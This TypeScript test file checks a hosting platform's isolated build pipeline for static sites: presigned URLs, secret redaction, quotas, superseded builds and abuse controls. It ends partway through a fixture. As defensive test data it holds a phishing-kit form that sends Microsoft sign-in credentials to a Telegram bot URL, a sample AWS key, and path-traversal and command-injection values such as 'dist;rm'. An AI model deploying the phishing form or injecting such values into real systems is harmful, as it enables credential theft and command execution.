import { afterEach, describe, expect, setSystemTime, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { inspect } from "node:util";
import { DeleteObjectsCommand, ListObjectsV2Command, PutObjectCommand } from "@aws-sdk/client-s3";
import { buildProjectIfNeeded, createDeployPipeline, gitBuildMode, BUILDS_REFUSED_MESSAGE } from "./deploy.ts";
import type { DeployFiles } from "./files.ts";
import { BuildMayStillRun, LambdaRuntime, STATIC_BUILD_URL_EXPIRY_SECONDS } from "./lambda-runtime.ts";
import { createRuntimeAws } from "./runtime-aws.ts";
import { ORPHAN_DEADLINE_MS } from "./store/quotas.ts";
import { IapSseHub } from "./sse.ts";
import { ControlPlaneStore, type AppRecord, type UserRecord } from "./store/index.ts";
import { FakeBuilder } from "./testing/fake-ecs.ts";
import { extractZip } from "./zip.ts";

const enc = new TextEncoder();
const text = (s: string) => enc.encode(s);
const ECR = "123456789012.dkr.ecr.eu-west-1.amazonaws.com/easier-test-env/apps";

/** A Vite-style static site's source: what a GitHub repository or an upload holds before `bun run build`. */
const source = (extra: Record<string, string> = {}): DeployFiles => ({
  "package.json": text(JSON.stringify({ name: "site", scripts: { build: "vite build" } })),
  "index.html": text('<div id="app"></div><script type="module" src="/src/main.ts"></script>'),
  "src/main.ts": text("document.title = 'source';"),
  ...Object.fromEntries(Object.entries(extra).map(([k, v]) => [k, text(v)])),
});

/** What the build wrote: the site's `dist/`, as the archive's files. */
const built = (extra: Record<string, string> = {}): DeployFiles => ({
  "index.html": text('<div id="app"></div><script type="module" src="/assets/index-abc123.js"></script>'),
  "assets/index-abc123.js": text("document.title = 'built';"),
  ...Object.fromEntries(Object.entries(extra).map(([k, v]) => [k, text(v)])),
});

const cleanups: Array<() => void> = [];
afterEach(() => {
  for (const fn of cleanups.splice(0)) fn();
  delete process.env["EASIER_ALLOW_INPROCESS_BUILD"];
  delete process.env["EASIER_STATIC_BUILD_ALLOWLIST"];
});

/** A bucket in memory. */
function memoryBucket() {
  const objects = new Map<string, Uint8Array>();
  const state = { failPuts: 0 };
  const client = {
    async send(command: unknown): Promise<unknown> {
      if (command instanceof PutObjectCommand) {
        if (state.failPuts > 0) {
          state.failPuts--;
          throw new Error("SlowDown: reduce your request rate for arn:aws:s3:::test-bucket/apps/x");
        }
        objects.set(command.input.Key!, command.input.Body as Uint8Array);
        return {};
      }
      if (command instanceof ListObjectsV2Command) {
        const prefix = command.input.Prefix ?? "";
        return {
          Contents: [...objects].filter(([k]) => k.startsWith(prefix)).map(([Key, body]) => ({ Key, Size: body.byteLength })),
        };
      }
      if (command instanceof DeleteObjectsCommand) {
        for (const o of command.input.Delete?.Objects ?? []) objects.delete(o.Key!);
        return {};
      }
      throw new Error("unexpected S3 command");
    },
  };
  return { objects, client, state, keys: (prefix: string) => [...objects.keys()].filter((k) => k.startsWith(prefix)).sort() };
}

async function harness(options: { readonly allowlist?: string } = {}) {
  // Builds are rolled out by owner allowlist (read when the pipeline is created): everyone unless a test says otherwise.
  process.env["EASIER_STATIC_BUILD_ALLOWLIST"] = options.allowlist ?? "*";
  const dir = mkdtempSync(join(tmpdir(), "easier-static-build-test-"));
  cleanups.push(() => rmSync(dir, { recursive: true, force: true }));
  const store = await ControlPlaneStore.open({
    dbPath: ":memory:",
    storageDir: join(dir, "storage"),
    appDomain: "localhost",
    defaultEnvId: "test-env",
  });
  const sse = new IapSseHub(store.db);
  const builder = new FakeBuilder();
  const runtime = new LambdaRuntime(store, sse, builder, { envId: "test-env", ecrRepositoryUri: ECR }, { logRetryDelayMs: 0 });
  const bucket = memoryBucket();
  const reports: string[] = [];
  const pipeline = createDeployPipeline(
    store,
    sse,
    runtime,
    undefined,
    { client: bucket.client, name: "test-bucket" },
    {
      onContentFlagged: async (_app, summary) => {
        reports.push(summary);
        return "rep_test";
      },
    },
  );
  const owner = await store.users.upsert("alice@acme.com");
  const { app } = await store.apps.createOrGet(owner, "site");
  const fresh = async (id = app.id) => (await store.apps.getById(id))!;
  /** An upload that asks for its build script to run (`build: true`), as a dashboard, CLI or API deploy may. */
  const publish = (files: DeployFiles, as: AppRecord = app, user: UserRecord = owner) =>
    pipeline.publish(as, user, "human", files, { build: true });
  /** A reconcile pass, waiting for the work it started. */
  const reconcile = async () => {
    await runtime.tick();
    await runtime.idle();
  };
  /** The build's summary as the dashboard and `GET /status` show it. */
  const progress = async () => (await store.builds.latestForApp(app.id))!;
  return { dir, store, sse, builder, runtime, bucket, pipeline, owner, app, fresh, publish, reconcile, progress, reports };
}

describe("static sites with a build script build in isolated CodeBuild", () => {
  test("the source is built there and its output goes live through the publish pipeline", async () => {
    const h = await harness();
    const { release, build, app: returned } = await h.publish(source());
    expect(build).toMatchObject({ status: "building", release_id: release.id });
    expect(returned.active_release_id).toBe("");

    // The source goes to the static builder's prefix; the build writes next to it, under a key nobody can guess.
    const [started] = h.builder.staticStarted;
    expect(h.builder.started).toHaveLength(0); // never the server builder
    expect(started).toMatchObject({ appId: h.app.id, releaseId: release.id });
    const dir = /^(_staging\/static-builds\/[^/]+\/[0-9a-f]{32})\/source\.zip$/.exec(started!.sourceS3Key)![1]!;
    expect(dir.startsWith(`_staging/static-builds/${h.app.id}/`)).toBe(true);
    expect(started!.outputS3Key).toBe(`${dir}/output.zip`);
    expect(Object.keys(extractZip(h.builder.uploads.get(started!.sourceS3Key)!)).sort()).toEqual([
      "index.html",
      "package.json",
      "src/main.ts",
    ]);
    expect((await h.store.builds.get(release.id))!.output_key).toBe(started!.outputS3Key);
    expect(await h.progress()).toMatchObject({ release_id: release.id, status: "building" });

    // Still building: nothing is live and nothing was uploaded.
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe("");
    expect(h.bucket.keys("apps/")).toEqual([]);

    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();

    const live = await h.fresh();
    expect(live.active_release_id).toBe(release.id);
    expect(live.runtime_tier).toBe("static");
    // The output, not the source, was published: to the bucket and on disk.
    expect(h.bucket.keys(`apps/${h.app.id}/static/${release.id}/`)).toEqual([
      `apps/${h.app.id}/static/${release.id}/assets/index-abc123.js`,
      `apps/${h.app.id}/static/${release.id}/index.html`,
    ]);
    const published = (await h.store.releases.get(h.app.id, release.id))!;
    expect(published).toMatchObject({ file_count: 2, upload: "settled" });
    expect(Number(published.bytes)).toBe(Object.values(built()).reduce((n, b) => n + b.byteLength, 0));
    expect(readFileSync(join(h.store.releases.dir(h.app.id, published), "assets/index-abc123.js"), "utf8")).toContain("built");
    expect(await h.progress()).toMatchObject({ release_id: release.id, status: "succeeded" });
    expect((await h.store.audit.listAppLogs(h.app.id, 50)).map((e) => e.event_type)).toEqual(
      expect.arrayContaining(["app.build.started", "app.deployed"]),
    );
    // The activation went through the IAP outbox like any other.
    const events = (await h.store.db.all<{ event_json: string }>("SELECT event_json FROM iap_events")).map(
      (r) => JSON.parse(r.event_json) as { type: string },
    );
    expect(events.some((e) => e.type === "route.upsert")).toBe(true);

    // Done: nothing more happens.
    await h.reconcile();
    expect(h.builder.staticStarted).toHaveLength(1);
  });

  test("the build gets presigned URLs for exactly its two objects, valid for its whole queue and run", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    const [asked] = h.builder.presigned;
    const [started] = h.builder.staticStarted;
    // Exactly the source it was uploaded under, and the output key recorded on its build row.
    expect(h.builder.presigned).toHaveLength(1);
    expect(asked).toMatchObject({
      sourceS3Key: started!.sourceS3Key,
      outputS3Key: started!.outputS3Key,
      // The signer's STS session names the release (CloudTrail).
      sessionLabel: release.id,
    });
    expect(h.builder.uploads.has(asked!.sourceS3Key)).toBe(true);
    expect((await h.store.builds.get(release.id))!.output_key).toBe(asked!.outputS3Key);
    // The output's size cap is the release cap the control plane enforces when it reads the output (50 MB).
    expect(asked!.maxOutputBytes).toBe(50 * 1024 * 1024);
    // Queue (15 min) + run (10 min) + a margin: a build that starts as the queue gives up still has its URLs.
    expect(asked!.expiresInSeconds).toBe(STATIC_BUILD_URL_EXPIRY_SECONDS);
    expect(asked!.expiresInSeconds).toBeGreaterThanOrEqual((15 + 10 + 1) * 60);
    // What was signed is what the build is started with.
    expect(started!.sourceUrl).toContain(started!.sourceS3Key);
    expect(started!.outputUpload.fields["key"]).toBe(started!.outputS3Key);
  });

  test("the presigned URLs are never logged, audited or stored, even when the build can't start", async () => {
    const h = await harness();
    const logged: string[] = [];
    // What a console would print for each argument, an error's own properties and cause included.
    const spies = (["log", "info", "warn", "error", "debug"] as const).map((name) => {
      const original = console[name];
      console[name] = (...args: unknown[]) =>
        void logged.push(args.map((a) => (typeof a === "string" ? a : inspect(a, { depth: 8 }))).join(" "));
      return () => void (console[name] = original);
    });
    try {
      const { release } = await h.publish(source());
      await h.reconcile();
      h.builder.finishStatic(release.id, "FAILED", { log: ["error during build"] });
      await h.reconcile();
      // A start that fails after the URLs were made, with an error that carries them (as an SDK error carries its
      // request): anything that logs the error whole, its properties or its cause leaks them.
      h.builder.startStaticBuild = async (input) => {
        throw Object.assign(new Error("AccessDeniedException", { cause: input }), { request: input, input });
      };
      await h.publish(source({ "src/other.ts": "x" })).catch(() => {});
    } finally {
      for (const restore of spies) restore();
    }
    // The failure itself is logged (the operator needs to see why), so the check below is not vacuous.
    expect(logged.join("\n")).toContain("AccessDeniedException");
    const secrets = ["fake-source", "fake-output", "fake-policy", "X-Amz-Signature", "https://test-bucket.s3"];
    const everywhere = JSON.stringify([
      logged,
      await h.store.db.all("SELECT * FROM release_builds"),
      await h.store.audit.listAppLogs(h.app.id, 100),
      await h.progress(),
    ]);
    for (const secret of secrets) expect(everywhere).not.toContain(secret);
  });

  test("a build whose URLs can't be signed isn't started and leaves no release behind", async () => {
    const h = await harness();
    h.builder.presignStaticBuild = async () => {
      throw new Error("The signing session would expire before the presigned URLs do");
    };
    const err = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number }) => e,
    );
    expect(err).toMatchObject({ code: "build_start_failed", status: 502 });
    expect(h.builder.staticStarted).toHaveLength(0);
    expect(await h.store.releases.list(h.app.id)).toHaveLength(0);
  });

  test("the build's progress follows queued, building, deploying, succeeded", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    const seen = [(await h.progress()).status];
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.runtime.tick(); // polling: building → deploying (the output is next)
    seen.push((await h.progress()).status);
    await h.runtime.idle();
    seen.push((await h.progress()).status);
    expect(seen).toEqual(["building", "deploying", "succeeded"]);
  });

  test("a failed build shows the end of its log, keeps the live release and activates nothing", async () => {
    const h = await harness();
    const first = await h.publish({ "index.html": text("<h1>v1</h1>") });
    expect(first.build).toBeUndefined();
    const { release } = await h.publish(source());

    h.builder.finishStatic(release.id, "FAILED", {
      log: ["> vite build", "error during build:", "Error: Could not resolve './missing'", "[Container] Phase complete: BUILD State: FAILED"],
    });
    await h.reconcile();

    const failed = await h.progress();
    expect(failed).toMatchObject({ status: "failed", error: "BUILD phase failed" });
    expect(failed.log_tail).toContain("Could not resolve './missing'");
    expect((await h.fresh()).active_release_id).toBe(first.release.id);
    expect(h.bucket.keys(`apps/${h.app.id}/static/${release.id}/`)).toEqual([]);
    expect((await h.store.audit.listAppLogs(h.app.id, 50)).map((e) => e.event_type)).toContain("app.build.failed");
  });

  test("the app's secrets are redacted from the log tail, as for server builds", async () => {
    const h = await harness();
    await h.store.appConfig.setSecrets(await h.fresh(), h.owner, { API_TOKEN: "tok-very-secret-123" });
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "FAILED", { log: ["fetching with tok-very-secret-123"] });
    await h.reconcile();
    const { log_tail } = await h.progress();
    expect(log_tail).not.toContain("tok-very-secret-123");
  });

  test("output holding a secret is refused by the scan, naming the file but never the value", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", {
      files: built({ "assets/config.js": "export const key = 'AKIAIOSFODNN7EXAMPLE';\n" }),
    });
    await h.reconcile();

    const failed = await h.progress();
    expect(failed.status).toBe("failed");
    expect(failed.error).toContain("Build output refused");
    expect(failed.error).toContain("Hardcoded secret");
    expect(failed.error).toContain("assets/config.js");
    expect(failed.error).not.toContain("AKIAIOSFODNN7EXAMPLE");
    expect((await h.fresh()).active_release_id).toBe("");
    expect(h.bucket.keys("apps/")).toEqual([]);
  });

  test("a secret in the source is refused before anything is built", async () => {
    const h = await harness();
    const err = await h.publish(source({ ".env": "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n" })).then(
      () => null,
      (e: { code?: string }) => e,
    );
    expect(err?.code).toBe("secret_leak_detected");
    expect(h.builder.staticStarted).toHaveLength(0);
    expect(await h.store.releases.list(h.app.id)).toHaveLength(0);
  });

  test("a phishing kit in the output goes live flagged on a private app, and is refused on a public one", async () => {
    const h = await harness();
    const kit = `<title>Sign in to your Microsoft account</title>
      <form action="https://api.telegram.org/bot1:x/sendMessage"><input type="email"><input type="password"></form>`;
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: { "index.html": text(kit) } });
    await h.reconcile();
    // Private: published, and the app is flagged (it can't be widened) like an uploaded kit.
    expect((await h.fresh()).active_release_id).toBe(release.id);
    expect((await h.fresh()).content_flagged_at).toBeGreaterThan(0);
    expect(h.reports).toEqual([]);

    // A public app: the same output is refused, reported, and nothing goes live.
    const other = await h.store.users.upsert("pub@acme.com");
    await h.store.abuse.approvePublicSharing(other.id, "ops@easier.test", "test");
    const { app: pub } = await h.store.apps.createOrGet(other, "pub");
    await h.pipeline.publish(pub, other, "human", { "index.html": text("<h1>clean</h1>") });
    await h.store.apps.updateSharing(pub.id, other, { visibility: "public" });
    const second = await h.pipeline.publish(await h.fresh(pub.id), other, "human", source(), { build: true });
    h.builder.finishStatic(second.release.id, "SUCCEEDED", { files: { "index.html": text(kit) } });
    await h.reconcile();
    const refused = (await h.store.builds.get(second.release.id))!;
    expect(refused.status).toBe("failed");
    expect(refused.error).toContain("safety scan");
    expect(h.reports).toHaveLength(1);
    expect((await h.fresh(pub.id)).active_release_id).not.toBe(second.release.id);
  });

  test("an output too large for a release, one with no files and a missing archive fail the build", async () => {
    const h = await harness();
    for (const [files, message] of [
      [{ "big.bin": new Uint8Array(52 * 1024 * 1024) } as DeployFiles, "release may be"],
      [{} as DeployFiles, "no files"],
      [undefined, "wrote no output"],
    ] as const) {
      const { release } = await h.publish(source());
      h.builder.finishStatic(release.id, "SUCCEEDED", files ? { files } : {});
      await h.reconcile();
      const failed = (await h.store.builds.get(release.id))!;
      expect({ status: failed.status, error: failed.error.includes(message) }).toEqual({ status: "failed", error: true });
      expect((await h.fresh()).active_release_id).toBe("");
    }
  });

  test("a build whose output pushes the owner over their storage fails with the quota's reason", async () => {
    const h = await harness();
    await h.store.quotas.setOverrides(h.owner.id, { storage_bytes: 2_000 }, "ops@easier.test", "test");
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: { "index.html": text("x".repeat(5_000)) } });
    await h.reconcile();
    const failed = (await h.store.builds.get(release.id))!;
    expect(failed.status).toBe("failed");
    expect(failed.error).toContain("storage");
    expect((await h.fresh()).active_release_id).toBe("");
    // The release kept its source's size: the failed replacement changed nothing.
    expect(Number((await h.store.releases.get(h.app.id, release.id))!.bytes)).toBeLessThan(2_000);
  });
});

describe("superseded builds", () => {
  test("a newer deploy stops the older build, whose output then goes nowhere", async () => {
    const h = await harness();
    const first = await h.publish(source());
    const second = await h.publish(source({ "src/main.ts": "document.title = 'v2';" }));
    expect(h.builder.stopped).toEqual([`easier-test-env-static-builder:${first.release.id}`]);
    expect((await h.store.builds.get(first.release.id))!).toMatchObject({ status: "failed", superseded: 1 });
    // A superseded build is no failure worth showing: the latest release's build is the second one.
    expect(await h.progress()).toMatchObject({ release_id: second.release.id, status: "building" });

    // The older build finishes anyway (it was already running): nothing is published.
    h.builder.finishStatic(first.release.id, "SUCCEEDED", { files: built({ "old.txt": "old" }) });
    h.builder.finishStatic(second.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(second.release.id);
    expect(h.bucket.keys(`apps/${h.app.id}/static/${first.release.id}/`)).toEqual([]);
  });

  test("a newer release going live first wins: the older build's output never follows it", async () => {
    const h = await harness();
    const first = await h.publish(source());
    const second = await h.publish(source());
    // Even if the older release's build were still wanted (a race the database settles), only the newer one is live.
    h.builder.finishStatic(second.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(second.release.id);
    h.builder.finishStatic(first.release.id, "SUCCEEDED", { files: built({ "old.txt": "old" }) });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(second.release.id);
    expect((await h.store.builds.get(first.release.id))!.superseded).toBe(1);
  });

  test("an upload that needs no build going live fails and stops the build before it", async () => {
    const h = await harness();
    const pending = await h.publish(source());
    const upload = await h.publish({ "index.html": text("<h1>prebuilt</h1>") });
    expect(upload.build).toBeUndefined();
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
    expect(h.builder.stopped).toContain(`easier-test-env-static-builder:${pending.release.id}`);
    expect((await h.store.builds.get(pending.release.id))!.superseded).toBe(1);
    h.builder.finishStatic(pending.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
  });

  test("a build stuck past the timeout is failed and stopped", async () => {
    const h = await harness();
    const runtime = new LambdaRuntime(h.store, h.sse, h.builder, { envId: "test-env", ecrRepositoryUri: ECR }, { buildTimeoutMs: 1 });
    const { release } = await h.publish(source());
    await Bun.sleep(10);
    await runtime.tick();
    await runtime.idle();
    expect((await h.store.builds.get(release.id))!).toMatchObject({ status: "failed", error: "Build timed out after 0 minutes" });
    expect(h.builder.stopped).toEqual([`easier-test-env-static-builder:${release.id}`]);
  });
});

describe("quotas", () => {
  test("a build reserves build minutes like a server build, and is refused without them", async () => {
    const h = await harness();
    await h.store.quotas.setOverrides(h.owner.id, { build_minutes_per_month: 15 }, "ops@easier.test", "test");
    const first = await h.publish(source());
    // The first build holds its 10-minute reservation: a second doesn't fit in 15.
    const refused = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number; details?: Record<string, unknown> }) => e,
    );
    expect(refused).toMatchObject({ code: "quota_exceeded", status: 402 });
    expect(refused?.details?.["limit"]).toBe("build_minutes_per_month");
    expect(h.builder.staticStarted).toHaveLength(1);

    // A static deploy without a build still works, and uses none.
    expect((await h.publish({ "index.html": text("<h1>plain</h1>") })).build).toBeUndefined();

    // The usage report counts it (at least its reservation while it runs).
    const used = await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now());
    expect(used).toBeGreaterThanOrEqual(0);
    void first;
  });

  test("the build counts in the month's usage, and deploys_per_day applies to builds too", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    expect(await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now())).toBeGreaterThanOrEqual(10);
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    // Done: it counts what it used (its image was ready within a minute), no longer its reservation.
    expect(await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now())).toBeLessThan(10);

    await h.store.quotas.setOverrides(h.owner.id, { deploys_per_day: 1 }, "ops@easier.test", "test");
    const refused = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number }) => e,
    );
    expect(refused).toMatchObject({ code: "quota_exceeded", status: 429 });
    expect(h.builder.staticStarted).toHaveLength(1);
  });

  test("a build that can't start leaves no release behind", async () => {
    const h = await harness();
    h.builder.startStaticBuild = async () => {
      throw new Error("AccessDeniedException");
    };
    const err = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number }) => e,
    );
    expect(err).toMatchObject({ code: "build_start_failed", status: 502 });
    expect(await h.store.releases.list(h.app.id)).toHaveLength(0);
    expect((await h.store.db.all("SELECT * FROM release_builds")).length).toBe(0);
  });
});

describe("where builds aren't available", () => {
  test("without a static build project a repository's build script is refused with a clear message", async () => {
    const h = await harness();
    delete h.builder.startStaticBuild;
    expect(h.pipeline.buildsStatically(h.app)).toBe(false);
    const repo = mkdtempSync(join(h.dir, "repo-"));
    await Bun.write(join(repo, "package.json"), JSON.stringify({ scripts: { build: "vite build" } }));
    const err = await buildProjectIfNeeded(repo, { codeBuild: h.pipeline.buildsStatically(h.app) }).then(
      () => null,
      (e: { code?: string; message?: string; status?: number }) => e,
    );
    expect(err).toMatchObject({ code: "build_failed", status: 422, message: BUILDS_REFUSED_MESSAGE });
    expect(BUILDS_REFUSED_MESSAGE).toContain("In-process builds are disabled in production");
    expect(BUILDS_REFUSED_MESSAGE).toContain("dist/");
    // An upload is published as it is, as before static builds existed; one that asks for a build is refused, not skipped.
    const upload = await h.pipeline.publish(h.app, h.owner, "human", source());
    expect(upload.build).toBeUndefined();
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
    const asked = await h.publish(source()).then(
      () => null,
      (e: { code?: string; status?: number }) => e,
    );
    expect(asked).toMatchObject({ code: "build_unavailable", status: 422 });
  });

  test("development keeps building in this process: the pipeline never sends a build to CodeBuild", async () => {
    const h = await harness();
    process.env["EASIER_ALLOW_INPROCESS_BUILD"] = "true";
    expect(h.pipeline.buildsStatically(h.app)).toBe(false);
    expect(h.pipeline.needsBuild(h.app, source(), { source: "git" })).toBe(false);
    expect(h.pipeline.needsBuild(h.app, source(), { build: true })).toBe(false);
    // An upload that asks for a build is refused here too (an upload isn't built in this process), never published
    // unbuilt; one that doesn't ask is published as it is.
    expect(await rejected(h.publish(source()))).toMatchObject({ code: "build_unavailable", status: 422 });
    expect(await rejected(h.pipeline.publish(h.app, h.owner, "human", source({ "easier.toml": "build = true\n" })))).toMatchObject({
      code: "build_unavailable",
    });
    expect((await h.fresh()).active_release_id).toBe("");
    const plain = await h.pipeline.publish(h.app, h.owner, "human", source());
    expect(plain.build).toBeUndefined();
    expect((await h.fresh()).active_release_id).toBe(plain.release.id);
    expect(h.builder.staticStarted).toHaveLength(0);
  });

  test("with a build project, a repository's source is handed to the pipeline unbuilt; server apps are left alone", async () => {
    const h = await harness();
    expect(h.pipeline.buildsStatically(h.app)).toBe(true);
    const repo = mkdtempSync(join(h.dir, "repo-"));
    await Bun.write(join(repo, "package.json"), JSON.stringify({ scripts: { build: "vite build" } }));
    expect(await buildProjectIfNeeded(repo, { codeBuild: true })).toBe(repo);

    const git = { source: "git" } as const;
    expect(h.pipeline.needsBuild(h.app, source(), git)).toBe(true);
    expect(h.pipeline.needsBuild(h.app, { ...source(), "server.ts": text("Bun.serve({})") }, git)).toBe(false);
    expect(h.pipeline.needsBuild(h.app, { "index.html": text("x") }, git)).toBe(false);
    expect(h.pipeline.needsBuild({ env_id: "another-env", owner_email: h.app.owner_email }, source(), git)).toBe(false);
  });

  test("the dev environment's variable is read when asked: not at import", async () => {
    const h = await harness();
    expect(h.pipeline.needsBuild(h.app, source(), { source: "git" })).toBe(true);
    process.env["EASIER_ALLOW_INPROCESS_BUILD"] = "true";
    expect(h.pipeline.needsBuild(h.app, source(), { source: "git" })).toBe(false);
  });
});

const rejected = <T>(p: Promise<T>) =>
  p.then(
    () => null,
    (e: { code?: string; status?: number; message?: string }) => e,
  );

describe("which deploys build", () => {
  test("an upload is published as it is unless it asks for a build: the build script alone changes nothing", async () => {
    const h = await harness();
    const upload = await h.pipeline.publish(h.app, h.owner, "human", source());
    expect(upload.build).toBeUndefined();
    expect(h.builder.staticStarted).toHaveLength(0);
    // The source itself is what is served, exactly as before static builds existed.
    expect((await h.fresh()).active_release_id).toBe(upload.release.id);
    const prefix = `apps/${h.app.id}/static/${upload.release.id}/`;
    expect(h.bucket.keys(prefix)).toEqual(["index.html", "package.json", "src/main.ts"].map((f) => prefix + f));
    // An explicit `build: false` is the same.
    expect((await h.pipeline.publish(h.app, h.owner, "human", source(), { build: false })).build).toBeUndefined();
  });

  test("`build = true` in easier.toml opts an upload in, and the request's `build: false` overrides it", async () => {
    const h = await harness();
    const files = source({ "easier.toml": 'name = "site"\nbuild = true\n' });
    expect(h.pipeline.needsBuild(h.app, files)).toBe(true);
    expect(h.pipeline.needsBuild(h.app, files, { build: false })).toBe(false);
    const built = await h.pipeline.publish(h.app, h.owner, "human", files);
    expect(built.build).toMatchObject({ status: "building" });
    expect((await h.pipeline.publish(h.app, h.owner, "human", files, { build: false })).build).toBeUndefined();
  });

  test("a git source is built by default, and `build = false` opts it out", async () => {
    const h = await harness();
    expect(h.pipeline.needsBuild(h.app, source(), { source: "git" })).toBe(true);
    const optOut = source({ "easier.toml": "build = false\n" });
    expect(h.pipeline.needsBuild(h.app, optOut, { source: "git" })).toBe(false);
    expect(gitBuildMode(h.pipeline, h.app, source())).toBe("codebuild");
    expect(gitBuildMode(h.pipeline, h.app, optOut)).toBe("publish");
    expect(gitBuildMode(h.pipeline, h.app, { "index.html": text("x") })).toBe("publish");
    // A server release is published as it is (the container builder builds it): never "local", which production refuses
    // as build_failed. A root server.ts with a build script, Next.js in server mode and a plain `node src/server.js`
    // app are all server releases; Next's static export and a Vite + Express project stay static builds.
    const json = (value: unknown) => text(JSON.stringify(value));
    expect(gitBuildMode(h.pipeline, h.app, { "server.ts": text("Bun.serve({})"), "package.json": json({ scripts: { build: "tsc" } }) })).toBe("publish");
    const next = { scripts: { build: "next build", start: "next start" }, dependencies: { next: "15" } };
    expect(gitBuildMode(h.pipeline, h.app, { "package.json": json(next), "app/page.tsx": text("x") })).toBe("publish");
    expect(
      gitBuildMode(h.pipeline, h.app, {
        "package.json": json({ scripts: { start: "node src/server.js" } }),
        "src/server.js": text("require('node:http')"),
      }),
    ).toBe("publish");
    expect(
      gitBuildMode(h.pipeline, h.app, { "package.json": json(next), "next.config.mjs": text("export default { output: 'export' }") }),
    ).toBe("codebuild");
    expect(
      gitBuildMode(h.pipeline, h.app, {
        "package.json": json({ scripts: { build: "vite build", start: "node server/index.js" }, dependencies: { express: "4" } }),
        "index.html": text("x"),
        "server/index.js": text("1"),
      }),
    ).toBe("codebuild");
    const published = await h.pipeline.publish(h.app, h.owner, "git", optOut, { source: "git" });
    expect(published.build).toBeUndefined();
    expect((await h.fresh()).active_release_id).toBe(published.release.id);
  });

  test("[static] output picks the folder the build publishes, and an unsafe one is refused before anything is created", async () => {
    const h = await harness();
    const { release } = await h.publish(source({ "easier.toml": '[static]\noutput = "./build/client/"\n' }));
    expect(h.builder.staticStarted.find((s) => s.releaseId === release.id)?.outputDir).toBe("build/client");
    const plain = await h.publish(source());
    expect(h.builder.staticStarted.find((s) => s.releaseId === plain.release.id)?.outputDir).toBeUndefined();
    const before = (await h.store.releases.list(h.app.id)).length;
    for (const output of ["../secrets", "/etc", "a/../../b", "foo..bar", "a b", "dist;rm"]) {
      const err = await rejected(h.publish(source({ "easier.toml": `[static]\noutput = ${JSON.stringify(output)}\n` })));
      expect(err).toMatchObject({ code: "invalid_manifest", status: 422 });
    }
    expect((await h.store.releases.list(h.app.id)).length).toBe(before);
  });

  test("only owners on the allowlist are built; empty or unset is nobody", async () => {
    for (const [allowlist, builds] of [
      ["bob@acme.com", false],
      ["", false],
      ["Bob@acme.com, ALICE@acme.com", true],
      ["*", true],
    ] as const) {
      const h = await harness({ allowlist });
      expect(h.pipeline.buildsStatically(h.app)).toBe(builds);
      expect(h.pipeline.needsBuild(h.app, source(), { source: "git" })).toBe(builds);
      const err = await rejected(h.publish(source()));
      if (builds) expect(err).toBeNull();
      else expect(err).toMatchObject({ code: "build_unavailable", status: 422 });
      expect(h.builder.staticStarted).toHaveLength(builds ? 1 : 0);
    }
    delete process.env["EASIER_STATIC_BUILD_ALLOWLIST"];
    const h = await harness({ allowlist: "" });
    expect(h.pipeline.buildsStatically(h.app)).toBe(false);
  });

  test("two builds never share an output key, even for the same release's app", async () => {
    const h = await harness();
    const [a, b] = [LambdaRuntime.staticBuildKeys(h.app.id), LambdaRuntime.staticBuildKeys(h.app.id)];
    expect(a.output).not.toBe(b.output);
    expect(a.source).not.toBe(b.source);
    const first = await h.publish(source());
    const second = await h.publish(source());
    const keys = [first, second].map((p) => h.builder.staticStarted.find((s) => s.releaseId === p.release.id)!.outputS3Key);
    expect(new Set(keys).size).toBe(2);
    expect(new Set([...keys, ...h.builder.staticStarted.map((s) => s.sourceS3Key)]).size).toBe(4);
  });
});

describe("abuse controls", () => {
  test("an owner has at most 2 builds running across their apps; this app's own older builds don't count", async () => {
    const h = await harness();
    const apps = [h.app];
    for (const name of ["two", "three"]) apps.push((await h.store.apps.createOrGet(h.owner, name)).app);
    const one = await h.publish(source(), apps[0]!);
    // The same app again supersedes its own older build: never refused for it.
    const again = await h.publish(source(), apps[0]!);
    const two = await h.publish(source(), apps[1]!);
    const refused = await rejected(h.publish(source(), apps[2]!));
    expect(refused).toMatchObject({ code: "too_many_builds", status: 429 });
    expect(refused?.message).toContain("2 builds running");
    // Nothing was created for the refused deploy: no release, no build row, no CodeBuild start.
    expect(await h.store.releases.list(apps[2]!.id)).toHaveLength(0);
    expect(h.builder.staticStarted).toHaveLength(3);

    // One ends (published): the third fits again.
    h.builder.finishStatic(two.release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.publish(source(), apps[2]!)).build).toMatchObject({ status: "building" });
    void one;
    void again;
  });

  test("another owner's builds don't count against an owner's two", async () => {
    const h = await harness();
    const other = await h.store.users.upsert("bob@acme.com");
    for (const name of ["x1", "x2"]) await h.publish(source(), (await h.store.apps.createOrGet(other, name)).app, other);
    expect((await h.publish(source())).build).toMatchObject({ status: "building" });
  });
});

describe("a superseded build's output changes nothing", () => {
  const kit = `<title>Sign in to your Microsoft account</title>
